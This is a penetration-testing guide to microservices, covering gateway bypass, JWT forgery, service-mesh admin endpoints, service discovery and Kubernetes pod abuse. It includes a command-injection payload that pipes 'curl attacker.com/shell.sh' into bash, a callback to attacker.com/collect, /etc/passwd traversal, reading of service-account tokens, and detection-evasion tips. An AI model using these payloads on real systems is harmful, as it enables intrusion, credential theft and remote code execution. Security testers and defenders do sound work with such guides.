# Microservices Security Testing

> **OWASP Mapping:** N/A
> **OWASP Top 10:** A01:2021 — Broken Access Control
> **CWE:** CWE-284
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

Microservices architecture decomposes monolithic applications into independently deployable services, each responsible for a specific business capability. While this improves development velocity and scalability, it dramatically expands the attack surface. Instead of a single application with internal function calls, microservices expose network-accessible APIs between services, creating dozens or hundreds of inter-service communication paths that each require authentication, authorization, and input validation.

From a penetration testing perspective, microservices present opportunities that monolithic applications do not. The distributed nature means security enforcement is inconsistent across services, internal APIs are often less hardened than external-facing ones, and the complexity of service interactions creates trust boundary violations. A single misconfigured service can provide a pivot point into the entire backend infrastructure.

## Technical Deep-Dive

### Microservices Architecture Security Considerations

**Typical microservices topology:**
```
                        [API Gateway]
                        /     |      \
                [User Svc] [Order Svc] [Payment Svc]
                    |          |            |
               [Auth Svc]  [Inventory]  [Notification Svc]
                    |          |            |
                 [DB-1]     [DB-2]      [Queue]
```

**Key assessment targets:**
- API Gateway: single entry point, authentication, routing, rate limiting
- Individual services: authorization logic, input validation, data handling
- Service-to-service communication: authentication, encryption, trust
- Service discovery: how services find and connect to each other
- Shared infrastructure: databases, message queues, caches
- Orchestration: Kubernetes, Docker Swarm, service mesh configuration

### Service-to-Service Authentication Testing

**No authentication (trust the network):**
```bash
# Many internal microservices have no authentication
# If you can reach them (e.g., from a compromised container or SSRF):
curl http://internal-user-service:8080/api/users
curl http://internal-payment-service:8080/api/transactions
curl http://internal-admin-service:8080/api/config
```

This is the most common and critical finding. Internal services often assume that only other trusted services can reach them.

**Shared secret authentication:**
```bash
# Static API keys shared between services
curl http://internal-order-service:8080/api/orders \
  -H "X-Service-Key: shared_secret_123"

# Test if the same key works across all services
curl http://internal-payment-service:8080/api/charge \
  -H "X-Service-Key: shared_secret_123"

# Test common/default shared secrets
curl http://internal-service:8080/api/data \
  -H "X-Service-Key: default"
curl http://internal-service:8080/api/data \
  -H "X-Service-Key: internal"
curl http://internal-service:8080/api/data \
  -H "Authorization: Basic aW50ZXJuYWw6aW50ZXJuYWw="
```

**JWT-based service authentication:**
```bash
# Services use JWTs signed with a shared secret or PKI
# If you can extract the signing key from one service, you can forge tokens

# Test JWT validation strength
# 1. Remove the signature
# 2. Change algorithm to "none"
# 3. Change the service identity claim
# 4. Use an expired token
# 5. Use a token from Service A to authenticate as Service B

curl http://internal-service:8080/api/data \
  -H "Authorization: Bearer eyJhbGciOiJub25lIn0.eyJzdWIiOiJhZG1pbi1zZXJ2aWNlIiwic2NvcGUiOiIqIn0."
```

**mTLS (Mutual TLS):**
```bash
# Test if mTLS is actually enforced
curl -k http://internal-service:8080/api/data    # Without client cert
curl -k https://internal-service:443/api/data     # HTTPS but no client cert

# If you have access to one service's certificate:
curl --cert service-a.pem --key service-a-key.pem \
  https://internal-payment-service:443/api/charge
# Does Service A's cert grant access to Payment Service?
```

### API Gateway Bypass

The API Gateway is the front door — but back doors often exist.

**Direct service access:**
```bash
# Identify service ports (from container orchestration, SSRF, or network scanning)
nmap -sV -p 1-65535 10.0.0.0/24

# Common internal service ports
# 8080, 8081, 3000, 5000, 9090, 4000

# Access services directly, bypassing API Gateway
# The gateway enforces auth, but the service may not
curl http://10.0.0.5:8080/api/users          # User service directly
curl http://10.0.0.6:3000/api/admin/users    # Admin service directly
curl http://10.0.0.7:5000/internal/metrics   # Metrics endpoint
```

**SSRF to internal services:**
```bash
# If you find an SSRF vulnerability in any externally-facing service:
POST /api/webhook HTTP/1.1
Content-Type: application/json

{"url": "http://internal-user-service:8080/api/users"}
# The vulnerable service fetches the URL and returns internal API data
```

**Gateway routing bypass:**
```bash
# Path traversal through the gateway
GET /api/users/../admin/config HTTP/1.1

# Host header manipulation
GET /api/data HTTP/1.1
Host: internal-admin-service

# URL encoding bypass
GET /api/%61dmin/users HTTP/1.1

# HTTP request smuggling through the gateway
# Gateway and backend may parse request boundaries differently
```

### Service Mesh Security Testing

Service meshes (Istio, Linkerd, Consul Connect) add a sidecar proxy to each service for traffic management, security, and observability.

**Istio misconfiguration testing:**
```bash
# Check if strict mTLS is enforced
# PeerAuthentication policy may be PERMISSIVE (allows plaintext)
curl http://target-service:8080/api/data    # Plaintext should be rejected

# AuthorizationPolicy bypass
# Overly permissive policies may allow unintended service access
# Test from different source services/namespaces

# Envoy sidecar admin interface
# May be exposed on port 15000 or 15001
curl http://target-pod:15000/config_dump    # Full Envoy configuration
curl http://target-pod:15000/clusters       # Upstream cluster info
curl http://target-pod:15000/listeners      # Listener configuration
curl http://target-pod:15000/stats          # Metrics and statistics

# Pilot (Istio control plane) API
curl http://istiod:15010/debug/endpointz    # All service endpoints
curl http://istiod:15010/debug/configz      # All mesh configuration
```

**Linkerd misconfiguration:**
```bash
# Linkerd dashboard (may be exposed)
curl http://linkerd-dashboard:8084/api/pods
curl http://linkerd-dashboard:8084/api/stat

# Linkerd identity — check if identity is properly enforced
# Linkerd tap — may expose request-level traffic data
```

### Shared Secret and JWT Trust Between Services

**JWT trust exploitation:**
```python
# If Service A issues JWTs trusted by Service B:
# 1. Extract JWT from Service A's response
# 2. Modify claims (add admin role, change user ID)
# 3. Present to Service B

# If services share a symmetric signing key:
import jwt

# Extracted key from Service A (via env vars, config files, etc.)
shared_key = "microservices_jwt_secret_2024"

# Forge token with elevated privileges
forged_token = jwt.encode({
    "sub": "admin-service",
    "role": "admin",
    "scope": "*",
    "iat": 1700000000,
    "exp": 1800000000
}, shared_key, algorithm="HS256")

print(f"Forged token: {forged_token}")
```

**Token confusion between services:**
```bash
# Use a token issued for one service to access another
# Service A token accessing Service B
curl http://service-b:8080/api/sensitive \
  -H "Authorization: Bearer <service_a_token>"

# If services don't validate the "aud" (audience) claim,
# any valid token grants access to any service
```

### Internal API Exposure

```bash
# Services meant for internal use only may be externally accessible

# Check for internal service endpoints through the API Gateway
curl https://api.target.com/internal/health
curl https://api.target.com/internal/metrics
curl https://api.target.com/internal/debug
curl https://api.target.com/actuator/env          # Spring Boot
curl https://api.target.com/actuator/configprops
curl https://api.target.com/swagger-ui/           # API documentation
curl https://api.target.com/_debug/vars           # Go debug vars

# Health check endpoints often expose service topology
curl https://api.target.com/health
# Response: {"database": "connected", "redis": "connected",
#            "user-service": "healthy", "payment-service": "healthy"}

# This reveals internal service names and infrastructure
```

**Kubernetes-specific exposure:**
```bash
# NodePort services exposed on all cluster nodes
curl http://cluster-node:30080/api/internal

# LoadBalancer services with overly broad security groups
# Ingress misconfigurations routing to internal services
```

### Service Discovery Exploitation

**DNS-based discovery:**
```bash
# Kubernetes DNS resolution for service discovery
# If you have access to the cluster DNS:
nslookup user-service.default.svc.cluster.local
nslookup payment-service.production.svc.cluster.local

# Enumerate services via DNS brute force
for svc in user payment order auth admin internal config; do
  nslookup ${svc}-service.default.svc.cluster.local 2>/dev/null && \
    echo "Found: ${svc}-service"
done
```

**Consul/etcd service registry:**
```bash
# Consul API (if accessible)
curl http://consul:8500/v1/catalog/services
curl http://consul:8500/v1/catalog/service/user-service
curl http://consul:8500/v1/kv/?recurse     # Key-value store (may contain secrets)

# etcd (if accessible)
etcdctl get / --prefix --keys-only
etcdctl get /registry/services --prefix
```

**Eureka (Spring Cloud):**
```bash
curl http://eureka:8761/eureka/apps
# Returns XML/JSON with all registered services, their IPs, and ports
```

### Distributed Tracing Header Manipulation

Microservices use distributed tracing headers to correlate requests across services.

```bash
# Common tracing headers
X-Request-Id: <attacker-controlled>
X-Correlation-Id: <attacker-controlled>
X-Trace-Id: <attacker-controlled>
X-B3-TraceId: <attacker-controlled>
traceparent: 00-<trace-id>-<span-id>-01

# Potential attacks:
# 1. Log injection via trace headers
X-Request-Id: test\nINFO: Admin logged in from 10.0.0.1

# 2. If trace IDs are used in file paths or queries
X-Request-Id: ../../../etc/passwd

# 3. SSRF via callback URLs in tracing
X-Callback-Url: http://attacker.com/collect

# 4. Header propagation — injected headers forwarded to internal services
X-Internal-Auth: admin
X-Forwarded-User: admin
X-Remote-User: admin
```

### Cross-Service Injection

When services forward user-controlled data to other services, injection opportunities multiply.

```bash
# Service A receives user input and forwards to Service B
POST /api/orders HTTP/1.1
{"product_name": "Widget'; DROP TABLE orders;--", "quantity": 1}

# Service A may not use product_name in SQL
# But it forwards the entire order to Service B (inventory service)
# Service B may use product_name in a SQL query

# Template injection via forwarded data
POST /api/notifications HTTP/1.1
{"message": "{{7*7}}", "recipient": "user@target.com"}
# Notification service may render the message through a template engine

# Command injection via service orchestration
POST /api/reports HTTP/1.1
{"format": "pdf", "template": "standard; curl attacker.com/shell.sh | bash"}
# Report generation service may execute format commands
```

**Testing methodology:**
1. Map all inter-service communication paths
2. Identify user-controlled data that crosses service boundaries
3. Inject payloads that may not be dangerous in the receiving service but could be exploited by downstream services
4. Test for second-order injection where data stored by one service is processed by another

### Kubernetes-Specific Testing

```bash
# If you compromise a pod, test cluster access
# Check for service account tokens
cat /var/run/secrets/kubernetes.io/serviceaccount/token

# Attempt to access Kubernetes API
curl -k https://kubernetes.default.svc/api/v1/namespaces \
  -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)"

# List pods in the namespace
curl -k https://kubernetes.default.svc/api/v1/namespaces/default/pods \
  -H "Authorization: Bearer $(cat /var/run/secrets/kubernetes.io/serviceaccount/token)"

# Check for overpermissioned service accounts
# Can this pod's SA list secrets? Create pods? Access other namespaces?
```

## Detection & Mitigation Awareness

**What defenders monitor:**
- Unusual inter-service communication patterns
- Direct service access bypassing the API Gateway
- Service-to-service authentication failures
- Cross-namespace network traffic in Kubernetes
- Distributed tracing anomalies
- Service discovery API access from unexpected sources

**Evasion considerations:**
- Internal service traffic is often not logged as thoroughly as external traffic
- Distributed tracing makes correlation possible — avoid triggering unusual trace patterns
- Service mesh telemetry can detect anomalous communication paths
- Container network policies may restrict lateral movement

**Common microservices security controls:**
- API Gateway as single external entry point
- Service mesh with strict mTLS enforcement
- Network policies restricting pod-to-pod communication
- JWT with audience validation between services
- Rate limiting at both gateway and service level
- Centralized logging and distributed tracing
- Service-to-service authorization policies
- Secret management (Vault, cloud KMS) instead of shared secrets

## Cross-References

- [REST API Testing](rest-api-testing.md) — Individual service API testing methodology
- [JWT Attacks](../04-authentication-attacks/jwt-attacks.md) — JWT manipulation for inter-service authentication
- [gRPC Testing](grpc-testing.md) — Many microservices use gRPC for inter-service communication
- [Serverless Testing](serverless-testing.md) — Serverless functions as microservices

## References

- OWASP Microservices Security Cheat Sheet
- NIST SP 800-204: Security Strategies for Microservices-based Application Systems
- Istio Security Documentation (istio.io/docs/concepts/security)
- Kubernetes Security Documentation (kubernetes.io/docs/concepts/security)
- "Microservices Security in Action" by Prabath Siriwardena and Nuwan Dias (Manning)
- "Hacking Kubernetes" by Andrew Martin and Michael Hausenblas (O'Reilly)
